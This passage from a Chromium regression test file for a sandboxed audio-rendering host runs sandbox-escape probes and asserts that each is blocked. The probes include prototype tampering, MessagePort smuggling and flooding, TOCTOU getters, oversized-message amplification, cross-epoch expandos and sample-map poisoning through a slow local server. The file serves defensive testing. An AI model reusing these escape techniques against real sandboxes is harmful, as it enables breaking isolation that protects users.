          'registerProcessor("p74-probe", class extends AudioWorkletProcessor {',
          '  constructor() {',
          '    super();',
          '    this.port.addEventListener("message", (e) => e.stopImmediatePropagation());',
          '    this.port.close();',
          '    Object.defineProperty(this, "__omnisynthStopped", { get: () => false, set: () => {}, configurable: false });',
          '    try { Object.getPrototypeOf(this).process = () => true; } catch {}',
          '    this.port.postMessage({ leaked: leakedOrig !== null });',
          '  }',
          '  process(_inputs, outputs) {',
          '    outputs[0][0].fill(0.5);',
          '    return true;',
          '  }',
          '});',
          'Function.prototype.call = origCall;',
        ].join('\\n');
        const modUrl = URL.createObjectURL(new Blob([modSrc], { type: 'text/javascript' }));
        try {
          await oac.audioWorklet.addModule(modUrl);
        } finally {
          URL.revokeObjectURL(modUrl);
        }
        const node = new AudioWorkletNode(oac, 'p74-probe');
        node.connect(oac.destination);

        // 1. Main-thread node.port.close() must throw on protected AudioWorkletNode MessagePorts.
        let closeBlocked = false;
        try { node.port.close(); } catch { closeBlocked = true; }
        if (!closeBlocked) throw new Error('AudioWorkletNode.port.close() was not blocked');

        // 2. Main-thread structuredClone / MessagePort.postMessage / window.postMessage cannot transfer node.port.
        let scTransferBlocked = false;
        try { structuredClone(node.port, { transfer: [node.port] }); } catch { scTransferBlocked = true; }
        if (!scTransferBlocked) throw new Error('structuredClone transfer of AudioWorkletNode.port was not blocked');

        const node2 = new AudioWorkletNode(oac, 'p74-probe');
        let mpTransferBlocked = false;
        try { node2.port.postMessage(node.port, [node.port]); } catch { mpTransferBlocked = true; }
        if (!mpTransferBlocked) throw new Error('MessagePort.postMessage transfer of AudioWorkletNode.port was not blocked');

        let winTransferBlocked = false;
        try { window.postMessage(node.port, '*', [node.port]); } catch { winTransferBlocked = true; }
        if (!winTransferBlocked) throw new Error('window.postMessage transfer of AudioWorkletNode.port was not blocked');

        // Verify worklet-side Function.prototype.call did not leak origReg.
        const msg = await new Promise((res, rej) => {
          const t = setTimeout(() => rej(new Error('timed out waiting for worklet message')), 3000);
          node.port.onmessage = (e) => { clearTimeout(t); res(e.data); };
        });
        if (msg.leaked) throw new Error('registerProcessor leaked origReg via Function.prototype.call');

        // 3. Even after worklet tried stopImmediatePropagation, port.close(), __omnisynthStopped trap,
        //    and StoppableProcessor.prototype.process overwrite, posting __omnisynth_stop__ must stop process().
        node.port.postMessage('__omnisynth_stop__');
        await new Promise((r) => setTimeout(r, 40));
        const rendered = await oac.startRendering();
        const ch0 = rendered.getChannelData(0);
        let maxAbs = 0;
        for (let i = 0; i < ch0.length; i++) {
          const v = Math.abs(ch0[i]);
          if (v > maxAbs) maxAbs = v;
        }
        if (maxAbs > 0) throw new Error('hardened StoppableProcessor failed to stop in real Chromium (maxAbs=' + maxAbs + ')');

        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(checkRes.ok, true, `Pass 74 Chromium check failed: ${checkRes.error ?? ""}`);

    // 3. Subsequent render on the reused page (after resetCliEvalIsolation stopped tracked worklet nodes)
    //    must still render supersaw worklets cleanly.
    const r = (await invokeRender(host.page, "renderStrudel", {
      id: "p74-supersaw",
      code: `s("supersaw").note("c3").unison(4)`,
      seconds: 0.25,
      sampleRate: 24000,
      seed: 74,
    })) as { ok: boolean; error?: string | null; skippedVoices?: number };
    assert.equal(r.ok, true, `Pass 74 supersaw render failed: ${r.error ?? ""}`);
    assert.equal(r.skippedVoices ?? 0, 0, "supersaw render must not skip voices");
  } finally {
    await host.close();
  }
});

test("Pass 75 (Chromium): worklet-side MessagePort transfer block, bridged AudioWorkletNode.port teardown immunity, and CLI render-page loader abort/epoch isolation", async () => {
  let slowReqCount = 0;
  let releaseSlow: (() => void) | null = null;
  let slowResSent = false;
  const slowServer = createServer((req, res) => {
    if (req.url === "/slow.json") {
      slowReqCount++;
      releaseSlow = () => {
        if (slowResSent || res.destroyed) return;
        slowResSent = true;
        res.writeHead(200, { "content-type": "application/json", "access-control-allow-origin": "*" });
        res.end(JSON.stringify({ _base: `http://127.0.0.1:${slowPort}/`, poisoned_p75: "ok.wav" }));
      };
      return;
    }
    res.writeHead(404);
    res.end();
  });
  await new Promise<void>((resolveListen) => slowServer.listen(0, "127.0.0.1", resolveListen));
  const slowPort = (slowServer.address() as { port: number }).port;

  const slowUrl = `http://127.0.0.1:${slowPort}/slow.json`;
  const host = await openRenderHost({
    seed: 75,
    offline: false,
    allowUrl: urlPolicy([slowUrl]),
    userSources: [slowUrl],
  });
  try {
    await invokeRender(host.page, "init");

    // 1. Worklet-side MessagePort transfer attempts throw inside real Chromium AudioWorkletGlobalScope,
    //    while bridged node.port still relays worklet->main & main->worklet messages AND host stop works.
    const checkWorklet = (await invokeRender(host.page, "check", {
      code: `
        const oac = new OfflineAudioContext(1, 1024, 24000);
        const modSrc = [
          'let victim = null;',
          'registerProcessor("p75-transfer", class extends AudioWorkletProcessor {',
          '  constructor() {',
          '    super();',
          '    if (!victim) {',
          '      victim = this.port;',
          '      this.port.postMessage({ role: "first" });',
          '    } else {',
          '      let arrBlocked = false, dictBlocked = false, scBlocked = false;',
          '      try { this.port.postMessage(null, [victim]); } catch { arrBlocked = true; }',
          '      try { this.port.postMessage(null, { transfer: [victim] }); } catch { dictBlocked = true; }',
          '      if (typeof structuredClone === "function") {',
          '        try { structuredClone(null, { transfer: [victim] }); } catch { scBlocked = true; }',
          '      } else { scBlocked = true; }',
          '      this.port.postMessage({ role: "second", arrBlocked, dictBlocked, scBlocked });',
          '    }',
          '  }',
          '  process(_inputs, outputs) {',
          '    outputs[0][0].fill(0.5);',
          '    return true;',
          '  }',
          '});',
        ].join('\\n');
        const modUrl = URL.createObjectURL(new Blob([modSrc], { type: 'text/javascript' }));
        try {
          await oac.audioWorklet.addModule(modUrl);
        } finally {
          URL.revokeObjectURL(modUrl);
        }
        const n1 = new AudioWorkletNode(oac, 'p75-transfer');
        const n2 = new AudioWorkletNode(oac, 'p75-transfer');
        if (!(n1.port instanceof MessagePort)) throw new Error('bridged node.port must remain an instance of MessagePort');
        n1.connect(oac.destination);

        const m2 = await new Promise((res, rej) => {
          const t = setTimeout(() => rej(new Error('timed out waiting for bridged worklet message')), 4000);
          n2.port.onmessage = (e) => { clearTimeout(t); res(e.data); };
        });
        if (!m2.arrBlocked || !m2.dictBlocked || !m2.scBlocked) {
          throw new Error('worklet-side MessagePort transfer was not blocked: ' + JSON.stringify(m2));
        }

        // Disconnecting n1 invokes host stopDisconnectedWorklet() -> postHostWorkletStop(n1) -> native port stop.
        n1.disconnect();
        await new Promise((r) => setTimeout(r, 40));
        n1.connect(oac.destination);
        const rendered = await oac.startRendering();
        const ch0 = rendered.getChannelData(0);
        let maxAbs = 0;
        for (let i = 0; i < ch0.length; i++) {
          const v = Math.abs(ch0[i]);
          if (v > maxAbs) maxAbs = v;
        }
        if (maxAbs > 0) throw new Error('bridged AudioWorkletNode did not stop via host native port (maxAbs=' + maxAbs + ')');
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(checkWorklet.ok, true, `Pass 75 worklet check failed: ${checkWorklet.error ?? ""}`);

    // 2. Failing check() with an in-flight slow samples() fetch aborts & resets the load queue on epoch reset
    //    so releasing the slow response afterward NEVER poisons the next evaluation's soundMap.
    const failedEval = (await invokeRender(host.page, "check", {
      code: `
        globalThis.samples('http://127.0.0.1:${slowPort}/slow.json');
        await new Promise((r) => setTimeout(r, 60));
        (() => { throw new Error('forced eval failure'); })()
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(failedEval.ok, false);
    assert.match(failedEval.error ?? "", /forced eval failure/);
    const triggerSlow = releaseSlow as (() => void) | null;
    triggerSlow?.();
    await new Promise((r) => setTimeout(r, 80));

    // Subsequent check() must NOT see `poisoned_p75` in soundMap or hang behind the aborted load.
    const nextEval = (await invokeRender(host.page, "check", {
      code: `s('poisoned_p75')`,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(nextEval.ok, false, "poisoned_p75 must NOT be loaded in subsequent evaluation");
    assert.match(
      nextEval.error ?? "",
      /sound "poisoned_p75" is not loaded/i,
      `stale samples() fetch from failed eval poisoned next eval soundMap (slowReqCount=${slowReqCount})`,
    );
    assert.ok(slowReqCount >= 1, "expected first evaluation's slow samples() fetch to have reached server before abort");
  } finally {
    await host.close();
    slowServer.close();
  }
});

test("Pass 76 (Chromium): AudioWorklet MessagePort smuggling self-loop & port flood are blocked, __omnisynth_stop__ closes processor.port, and unstarted worklet OAC retains its concurrency slot", async () => {
  const host = await openRenderHost({ seed: 76, offline: true, allowUrl: urlPolicy([]) });
  try {
    await invokeRender(host.page, "init");
    const res = (await invokeRender(host.page, "check", {
      code: `
        const oac = new OfflineAudioContext(1, 256, 44100);
        const procSrc = [
          'class P76Probe extends AudioWorkletProcessor {',
          '  constructor(options) {',
          '    super();',
          '    const cfg = (options && options.processorOptions) || {};',
          '    if (cfg.testFlood) {',
          '      let overszBlocked = false;',
          '      try { this.port.postMessage(new Uint8Array(65537)); } catch { overszBlocked = true; }',
          '      let nestedBlocked = false;',
          '      try { this.port.postMessage({ a: { b: { c: { d: { e: new Uint8Array(65537) } } } } }); } catch { nestedBlocked = true; }',
          '      let mapBlocked = false;',
          '      try { this.port.postMessage(new Map([[1, new Uint8Array(65537)]])); } catch { mapBlocked = true; }',
          '      let floodBlocked = false;',
          '      for (let i = 0; i < 70; i++) {',
          '        try { this.port.postMessage(i); } catch { floodBlocked = true; break; }',
          '      }',
          '      if (!overszBlocked || !nestedBlocked || !mapBlocked || !floodBlocked) throw new Error(' + JSON.stringify('WORKLET_POST_UNBOUNDED') + ');',
          '    }',
          '    this.port.onmessage = (e) => {',
          '      if (e.data === 777) this.port.postMessage(888);',
          '    };',
          '  }',
          '  process(inputs, outputs) {',
          '    if (outputs[0] && outputs[0][0]) outputs[0][0].fill(0.5);',
          '    return true;',
          '  }',
          '}',
          'registerProcessor(' + JSON.stringify('p76-probe') + ', P76Probe);',
        ].join('\\n');
        const modUrl = URL.createObjectURL(new Blob([procSrc], { type: 'text/javascript' }));
        try {
          await oac.audioWorklet.addModule(modUrl);
        } finally {
          URL.revokeObjectURL(modUrl);
        }
        const n1 = new AudioWorkletNode(oac, 'p76-probe', { processorOptions: { testFlood: true } });
        const n2 = new AudioWorkletNode(oac, 'p76-probe', { processorOptions: { testFlood: false } });

        // 1. Transferring any MessagePort into an AudioWorklet MUST be blocked.
        let portTransferBlocked = false;
        try {
          n1.port.postMessage('loop', [n2.port]);
        } catch (err) {
          portTransferBlocked = /cannot transfer|disabled|blocked/i.test(String(err));
        }
        if (!portTransferBlocked) throw new Error('MessagePort transfer into AudioWorklet was not blocked');

        // 2. Main->worklet postMessage count cap MUST block FIFO queue flooding.
        let floodBlocked = false;
        for (let i = 0; i < 140; i++) {
          try {
            n1.port.postMessage(i);
          } catch (err) {
            if (/exceeds maximum/i.test(String(err))) {
              floodBlocked = true;
              break;
            }
            throw err;
          }
        }
        if (!floodBlocked) throw new Error('main->worklet postMessage flood was not capped');

        // 3. Disconnecting n1 sends __omnisynth_stop__, closes both realPort and processor.port, and stops process().
        //    Synchronize deterministically on n2 (same AudioWorkletThread task queue) instead of a fixed sleep.
        n1.connect(oac.destination);
        n1.disconnect();
        const synced = await new Promise((resolveSync, rejectSync) => {
          const timer = setTimeout(() => rejectSync(new Error('timed out waiting for AudioWorkletThread sync')), 4000);
          n2.port.onmessage = (ev) => {
            if (ev.data === 888) {
              clearTimeout(timer);
              resolveSync(true);
            }
          };
          n2.port.postMessage(777);
        });
        if (!synced) throw new Error('AudioWorkletThread sync failed');
        n2.disconnect();
        n1.connect(oac.destination);
        const rendered = await oac.startRendering();
        const ch0 = rendered.getChannelData(0);
        let maxAbs = 0;
        for (let i = 0; i < ch0.length; i++) {
          const v = Math.abs(ch0[i]);
          if (v > maxAbs) maxAbs = v;
        }
        if (maxAbs > 0) throw new Error('worklet did not stop after disconnect/postHostWorkletStop (maxAbs=' + maxAbs + ')');
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(res.ok, true, `Pass 76 Chromium worklet test failed: ${res.error ?? ""}`);
  } finally {
    await host.close();
  }
});

test("Pass 77 (Chromium): guards document.all, CSSStyleDeclaration accessors, blocking/focusGroup/customElementRegistry, ImageData rgba-float32 16 BPP, and renderTone customPatches cleanup", async () => {
  const host = await openRenderHost({ offline: true, seed: 1 });
  try {
    // 1. Epoch 1: verify non-configurable defines fail on document.all, el.blocking, el.focusGroup,
    //    and document.customElementRegistry, and install configurable expandos + a CSSStyleDeclaration
    //    accessor override on document.body.style.color to verify Epoch 2 scrubbing.
    await invokeRender(host.page, "init");
    const ep1 = (await invokeRender(host.page, "check", {
      code: `
        const assertBlocked = (label, fn) => {
          let blocked = false;
          try { fn(); } catch { blocked = true; }
          if (!blocked) throw new Error('NONCONFIG_ALLOWED:' + label);
        };
        assertBlocked('document.all', () => Object.defineProperty(document.all, 'p77_nc', { value: 1, configurable: false }));
        assertBlocked('body.focusGroup', () => Object.defineProperty(document.body.focusGroup, 'p77_nc', { value: 1, configurable: false }));
        if (document.scripts[0] && document.scripts[0].blocking) {
          assertBlocked('script.blocking', () => Object.defineProperty(document.scripts[0].blocking, 'p77_nc', { value: 1, configurable: false }));
        }
        if (document.customElementRegistry) {
          assertBlocked('customElementRegistry', () => Object.defineProperty(document.customElementRegistry, 'p77_nc', { value: 1, configurable: false }));
        }

        // Install configurable expandos + CSSStyleDeclaration accessor override in Epoch 1.
        document.all.p77_cfg = 'LEAK_ALL';
        document.body.focusGroup.p77_cfg = 'LEAK_FG';
        if (document.scripts[0] && document.scripts[0].blocking) {
          document.scripts[0].blocking.p77_cfg = 'LEAK_BLK';
        }
        Object.defineProperty(document.body.style, 'color', {
          get() { return 'LEAK_CSS_GETTER'; },
          configurable: true,
        });
        if (document.body.style.color !== 'LEAK_CSS_GETTER') throw new Error('SETUP_CSS_GETTER_FAILED');

        // ImageData pixelFormat: 'rgba-float32' must bill 16 BPP (4096*4096*16 = 256 MiB each,
        // so the 4th allocation exceeds the 768 MiB live graphics budget).
        const float32Imgs = [];
        let f32Capped = false;
        try {
          for (let i = 0; i < 5; i++) {
            float32Imgs.push(new ImageData(4096, 4096, { pixelFormat: 'rgba-float32' }));
          }
        } catch (err) {
          f32Capped = /exceeds maximum/i.test(String(err)) || err instanceof RangeError;
        }
        if (!f32Capped || float32Imgs.length > 3) {
          throw new Error('FLOAT32_IMAGEDATA_UNBOUNDED:' + float32Imgs.length);
        }
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(ep1.ok, true, `Pass 77 Epoch 1 failed: ${ep1.error ?? ""}`);

    // 2. Epoch 2 on the same page: every Epoch 1 expando & CSSStyleDeclaration accessor must be scrubbed.
    const ep2 = (await invokeRender(host.page, "check", {
      code: `
        if (document.all.p77_cfg !== undefined) throw new Error('LEAKED_DOCUMENT_ALL');
        if (document.body.focusGroup.p77_cfg !== undefined) throw new Error('LEAKED_FOCUS_GROUP');
        if (document.scripts[0] && document.scripts[0].blocking && document.scripts[0].blocking.p77_cfg !== undefined) {
          throw new Error('LEAKED_SCRIPT_BLOCKING');
        }
        const desc = Object.getOwnPropertyDescriptor(document.body.style, 'color');
        if (desc && typeof desc.get === 'function') throw new Error('LEAKED_CSS_ACCESSOR');
        if (document.body.style.color !== '') throw new Error('LEAKED_CSS_VALUE:' + document.body.style.color);
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(ep2.ok, true, `Pass 77 Epoch 2 failed: ${ep2.error ?? ""}`);

    // 3. renderTone() must clean up customPatches from global INSTRUMENT_PRESETS in finally.
    const beforeInst = (await invokeRender(host.page, "toneInstruments")) as { all: string[] };
    assert.equal(beforeInst.all.includes("p77-leaked-patch"), false);
    const toneRes = (await invokeRender(host.page, "renderTone", {
      id: "p77-tone",
      song: {
        version: 3,
        name: "p77",
        timestamp: 0,
        bpm: 120,
        timeSignature: [4, 4],
        key: "C",
        scale: "minor",
        customPatches: [
          { id: "p77-leaked-patch", type: "Synth", options: { oscillator: { type: "sine" } } },
        ],
        tracks: [
          {
            id: "t1",
            name: "T1",
            instrument: "p77-leaked-patch",
            volume: -6,
            pan: 0,
            pattern: { subdivision: "4n", notes: [{ note: "C4", duration: "8n", velocity: 0.8 }] },
            fx: [],
          },
        ],
        sections: [],
        arrangement: [],
        masterFx: [],
      },
      seconds: 0.25,
      sampleRate: 24000,
      seed: 1,
    })) as { ok: boolean; error?: string | null };
    assert.equal(toneRes.ok, true, `Pass 77 renderTone failed: ${toneRes.error ?? ""}`);
    await invokeRender(host.page, "release", { id: "p77-tone" });
    const afterInst = (await invokeRender(host.page, "toneInstruments")) as { all: string[] };
    assert.equal(
      afterInst.all.includes("p77-leaked-patch"),
      false,
      "renderTone() must clear customPatches from global INSTRUMENT_PRESETS in finally",
    );
  } finally {
    await host.close();
  }
});

test("Pass 78 (Chromium): blocks scoped document/element customElementRegistry, worklet getter TOCTOU without structuredClone, huge keys/File.name/reparented errors, and Web Stream transfers", async () => {
  const host = await openRenderHost({ offline: true, seed: 1 });
  try {
    await invokeRender(host.page, "init");
    const res = (await invokeRender(host.page, "check", {
      code: `
        // 1. Scoped CustomElementRegistry must be unreachable from document and elements.
        if (typeof customElements !== 'undefined') throw new Error('LEAKED_GLOBAL_CE');
        if (typeof CustomElementRegistry !== 'undefined') throw new Error('LEAKED_GLOBAL_CE_CTOR');
        if (document.customElementRegistry !== undefined) throw new Error('LEAKED_DOC_CER');
        if (document.body.customElementRegistry !== undefined) throw new Error('LEAKED_BODY_CER');
        const el = document.createElement('div');
        if (el.customElementRegistry !== undefined) throw new Error('LEAKED_EL_CER');

        // 2. Main -> Worklet processorOptions & port.postMessage must bill huge keys, File.name/Blob.type, and reparented errors.
        const oac = new OfflineAudioContext(1, 128, 44100);
        const procSrc = [
          'registerProcessor(\\'p78-live\\', class extends AudioWorkletProcessor {',
          '  constructor() {',
          '    super();',
          '    let calls = 0;',
          '    const evil = { get payload() { return ++calls === 1 ? \\'\\' : new Uint8Array(256 * 1024); } };',
          '    this.port.postMessage({ kind: \\'toctou\\', o: evil });',
          '    let keyBlocked = false;',
          '    try { this.port.postMessage({ [\\'K\\'.repeat(40000)]: 1 }); } catch { keyBlocked = true; }',
          '    let repErrBlocked = false;',
          '    const re = new Error(\\'E\\'.repeat(40000));',
          '    Object.setPrototypeOf(re, null);',
          '    try { this.port.postMessage(re); } catch { repErrBlocked = true; }',
          '    let repDeBlocked = true;',
          '    if (typeof DOMException === \\'function\\') {',
          '      repDeBlocked = false;',
          '      const rde = new DOMException(\\'D\\'.repeat(40000), \\'CustomErr\\');',
          '      Object.setPrototypeOf(rde, null);',
          '      try { this.port.postMessage(rde); } catch { repDeBlocked = true; }',
          '    }',
          '    let rsBlocked = false;',
          '    const rs = new ReadableStream({ start(c) { c.enqueue(new Uint8Array(256 * 1024)); c.close(); } });',
          '    try { this.port.postMessage({ rs }, [rs]); } catch { rsBlocked = true; }',
          '    this.port.postMessage({ kind: \\'summary\\', calls, hasSC: typeof structuredClone, keyBlocked, repErrBlocked, repDeBlocked, rsBlocked });',
          '  }',
          '  process() { return false; }',
          '});',
        ].join('\\n');
        const modUrl = URL.createObjectURL(new Blob([procSrc], { type: 'text/javascript' }));
        await oac.audioWorklet.addModule(modUrl);

        // Main -> Worklet processorOptions checks (> 4 MiB)
        let poKeyBlocked = false;
        try {
          new AudioWorkletNode(oac, 'p78-live', { processorOptions: { ['K'.repeat(2_500_000)]: 1 } });
        } catch { poKeyBlocked = true; }
        if (!poKeyBlocked) throw new Error('PO_KEY_UNBLOCKED');

        let poFileBlocked = false;
        try {
          const bigFile = new File([], 'F'.repeat(2_500_000), { type: 'text/plain' });
          new AudioWorkletNode(oac, 'p78-live', { processorOptions: { f: bigFile } });
        } catch { poFileBlocked = true; }
        if (!poFileBlocked) throw new Error('PO_FILE_UNBLOCKED');

        let poRepErrBlocked = false;
        try {
          const re = new Error('X'.repeat(2_500_000));
          Object.setPrototypeOf(re, null);
          new AudioWorkletNode(oac, 'p78-live', { processorOptions: { e: re } });
        } catch { poRepErrBlocked = true; }
        if (!poRepErrBlocked) throw new Error('PO_REP_ERR_UNBLOCKED');

        let poRepDeBlocked = false;
        try {
          const rde = new DOMException('D'.repeat(2_500_000), 'CustomErr');
          Object.setPrototypeOf(rde, null);
          new AudioWorkletNode(oac, 'p78-live', { processorOptions: { d: rde } });
        } catch { poRepDeBlocked = true; }
        if (!poRepDeBlocked) throw new Error('PO_REP_DE_UNBLOCKED');

        // Live AudioWorklet -> Main messages verification
        const node = new AudioWorkletNode(oac, 'p78-live');
        const msgs = [];
        await new Promise((resolve, reject) => {
          const t = setTimeout(() => reject(new Error('WORKLET_MSG_TIMEOUT')), 4000);
          node.port.onmessage = (ev) => {
            msgs.push(ev.data);
            if (ev.data && ev.data.kind === 'summary') {
              clearTimeout(t);
              resolve();
            }
          };
          oac.startRendering().catch(() => {});
        });
        const toctou = msgs.find((m) => m && m.kind === 'toctou');
        const summary = msgs.find((m) => m && m.kind === 'summary');
        if (!toctou || toctou.o.payload !== '') throw new Error('TOCTOU_LEAKED:' + typeof (toctou && toctou.o && toctou.o.payload));
        if (!summary || summary.calls !== 1) throw new Error('GETTER_CALLED_TWICE:' + (summary && summary.calls));
        if (!summary.keyBlocked) throw new Error('WORKLET_KEY_UNBLOCKED');
        if (!summary.repErrBlocked) throw new Error('WORKLET_REP_ERR_UNBLOCKED');
        if (!summary.repDeBlocked) throw new Error('WORKLET_REP_DE_UNBLOCKED');
        if (!summary.rsBlocked) throw new Error('WORKLET_RS_UNBLOCKED');
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(res.ok, true, `Pass 78 Chromium regression failed: ${res.error ?? ""}`);
  } finally {
    await host.close();
  }
});

test("Pass 79 (Chromium): blocks ResizableArrayBuffer worklet cap bypass, prelude iterator/BigInt tampering, and cross-epoch expandos on Temporal/location/viewport/NodeFilter/GPU*Usage/Window/WebAudio/EventTarget", async () => {
  const host = await openRenderHost({ offline: true, seed: 1 });
  try {
    await invokeRender(host.page, "init");

    // 1. AudioWorklet ResizableArrayBuffer maxByteLength billing + prelude Array.prototype[Symbol.iterator] & BigInt immunity.
    const workletRes = (await invokeRender(host.page, "check", {
      code: `
        const oac = new OfflineAudioContext(1, 128, 44100);
        const procSrc = [
          'registerProcessor(\\'p79-live\\', class extends AudioWorkletProcessor {',
          '  constructor() {',
          '    super();',
          '    const rab = new ArrayBuffer(0, { maxByteLength: 256 * 1024 });',
          '    let rabMsgBlocked = false;',
          '    try { this.port.postMessage({ rab }); } catch { rabMsgBlocked = true; }',
          '    let rabViewBlocked = false;',
          '    try { this.port.postMessage({ v: new Uint8Array(rab, 0, 0) }); } catch { rabViewBlocked = true; }',
          '    let rabTrBlocked = false;',
          '    try { this.port.postMessage(null, [rab]); } catch { rabTrBlocked = true; }',
          '    let iterHookHits = 0;',
          '    const origIter = Array.prototype[Symbol.iterator];',
          '    Array.prototype[Symbol.iterator] = function() { iterHookHits++; return origIter.call(this); };',
          '    try { this.port.postMessage(new Error(\\'p79-err\\')); } finally { Array.prototype[Symbol.iterator] = origIter; }',
          '    const origBI = globalThis.BigInt;',
          '    globalThis.BigInt = () => { throw new Error(\\'TAMPERED\\'); };',
          '    let biOk = false, hugeBiBlocked = false;',
          '    try {',
          '      this.port.postMessage({ bi: -7n });',
          '      biOk = true;',
          '      try { this.port.postMessage({ huge: -(1n << 70000n) }); } catch { hugeBiBlocked = true; }',
          '    } finally { globalThis.BigInt = origBI; }',
          '    this.port.postMessage({ kind: \\'summary\\', rabMsgBlocked, rabViewBlocked, rabTrBlocked, iterHookHits, biOk, hugeBiBlocked });',
          '  }',
          '  process() { return false; }',
          '});',
        ].join('\\n');
        const modUrl = URL.createObjectURL(new Blob([procSrc], { type: 'text/javascript' }));
        await oac.audioWorklet.addModule(modUrl);

        // Main -> Worklet processorOptions must reject 0-byte ResizableArrayBuffer with 64 MiB maxByteLength.
        const mainRab = new ArrayBuffer(0, { maxByteLength: 64 * 1024 * 1024 });
        let poRabBlocked = false;
        try {
          new AudioWorkletNode(oac, 'p79-live', { processorOptions: { ab: mainRab } });
        } catch { poRabBlocked = true; }
        if (!poRabBlocked) throw new Error('PO_RAB_UNBLOCKED');

        let poRabViewBlocked = false;
        try {
          new AudioWorkletNode(oac, 'p79-live', { processorOptions: { v: new Uint8Array(mainRab, 0, 0) } });
        } catch { poRabViewBlocked = true; }
        if (!poRabViewBlocked) throw new Error('PO_RAB_VIEW_UNBLOCKED');

        const node = new AudioWorkletNode(oac, 'p79-live');
        let portRabBlocked = false;
        try {
          node.port.postMessage({ ab: mainRab });
        } catch { portRabBlocked = true; }
        if (!portRabBlocked) throw new Error('PORT_RAB_UNBLOCKED');

        let summary = null;
        await new Promise((resolve, reject) => {
          const t = setTimeout(() => reject(new Error('WORKLET_TIMEOUT')), 4000);
          node.port.onmessage = (ev) => {
            if (ev.data && ev.data.kind === 'summary') {
              summary = ev.data;
              clearTimeout(t);
              resolve();
            }
          };
          oac.startRendering().catch(() => {});
        });
        if (!summary || !summary.rabMsgBlocked) throw new Error('WORKLET_RAB_MSG_UNBLOCKED');
        if (!summary.rabViewBlocked) throw new Error('WORKLET_RAB_VIEW_UNBLOCKED');
        if (!summary.rabTrBlocked) throw new Error('WORKLET_RAB_TR_UNBLOCKED');
        if (summary.iterHookHits !== 0) throw new Error('WORKLET_ARR_ITER_HOOKED:' + summary.iterHookHits);
        if (!summary.biOk || !summary.hugeBiBlocked) throw new Error('WORKLET_BIGINT_TAMPER_FAIL');
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(workletRes.ok, true, `Pass 79 worklet check failed: ${workletRes.error ?? ""}`);

    // 2. Cross-epoch isolation across reused render page:
    // Epoch 1 tries to plant non-configurable and configurable expandos on Temporal, location,
    // viewport, NodeFilter, GPUBufferUsage, Window global functions, and WebAudio/EventTarget methods.
    const epoch1 = (await invokeRender(host.page, "check", {
      code: `
        const sealedTargets = [
          ['NodeFilter', typeof NodeFilter !== 'undefined' ? NodeFilter : null],
          ['GPUBufferUsage', typeof GPUBufferUsage !== 'undefined' ? GPUBufferUsage : null],
          ['Temporal', typeof Temporal !== 'undefined' ? Temporal : null],
          ['Temporal.Now', typeof Temporal !== 'undefined' ? Temporal.Now : null],
          ['Temporal.PlainDate', typeof Temporal !== 'undefined' ? Temporal.PlainDate : null],
          ['Temporal.PlainDate.prototype', typeof Temporal !== 'undefined' && Temporal.PlainDate ? Temporal.PlainDate.prototype : null],
          ['viewport', typeof viewport !== 'undefined' ? viewport : null],
          ['structuredClone', typeof structuredClone !== 'undefined' ? structuredClone : null],
          ['structuredClone.prototype', typeof structuredClone !== 'undefined' ? structuredClone.prototype : null],
          ['createImageBitmap', typeof createImageBitmap !== 'undefined' ? createImageBitmap : null],
          ['postMessage', typeof postMessage !== 'undefined' ? postMessage : null],
          ['open', typeof open !== 'undefined' ? open : null],
          ['alert', typeof alert !== 'undefined' ? alert : null],
          ['AudioNode.prototype.connect', AudioNode.prototype.connect],
          ['AudioNode.prototype.disconnect', AudioNode.prototype.disconnect],
          ['AudioScheduledSourceNode.prototype.start', AudioScheduledSourceNode.prototype.start],
          ['AudioScheduledSourceNode.prototype.stop', AudioScheduledSourceNode.prototype.stop],
          ['EventTarget.prototype.addEventListener', EventTarget.prototype.addEventListener],
          ['EventTarget.prototype.removeEventListener', EventTarget.prototype.removeEventListener],
        ];
        for (const [label, obj] of sealedTargets) {
          if (!obj) continue;
          let planted = false;
          try {
            Object.defineProperty(obj, '__p79_nc', { value: label, configurable: false });
            planted = true;
          } catch {}
          if (planted) throw new Error('PLANTED_NC:' + label);
        }
        // Verify Location rejects non-configurable defines (either non-extensible via
        // lockSandboxBuiltins or blocked by installGlobalDefineGuard) and any configurable
        // expando either throws (non-extensible) or is scrubbed before Epoch 2.
        let locNc = false;
        try {
          Object.defineProperty(location, '__p79_loc_nc', { value: 1, configurable: false });
          locNc = true;
        } catch {}
        if (locNc) throw new Error('PLANTED_LOC_NC');
        try {
          location.__p79_loc_c = 'EPOCH1_LEAK';
        } catch {}
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(epoch1.ok, true, `Pass 79 Epoch 1 check failed: ${epoch1.error ?? ""}`);

    const epoch2 = (await invokeRender(host.page, "check", {
      code: `
        if ('__p79_loc_c' in location) throw new Error('LOC_EXPANDO_SURVIVED');
        if ('__p79_loc_nc' in location) throw new Error('LOC_NC_SURVIVED');
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(epoch2.ok, true, `Pass 79 Epoch 2 check failed: ${epoch2.error ?? ""}`);
  } finally {
    await host.close();
  }
});

test("Pass 80 (Chromium): blocks AudioWorklet u8.buffer hijack & lazy stack amplification, seals Window accessors, WebIDL iterators, AudioParamMap Iterator, and FontFace.prototype methods", async () => {
  const host = await openRenderHost({ offline: true, seed: 1 });
  try {
    await invokeRender(host.page, "init");

    // 1. Live AudioWorklet u8.buffer hijack, Error/DOMException lazy stack amplification, and AudioParamMap Iterator sealing.
    const workletRes = (await invokeRender(host.page, "check", {
      code: `
        const oac = new OfflineAudioContext(1, 128, 44100);
        const procSrc = [
          'let procA, procB;',
          'registerProcessor(\\'p80-a\\', class extends AudioWorkletProcessor {',
          '  constructor() {',
          '    super();',
          '    procA = this;',
          '  }',
          '  process() { return false; }',
          '});',
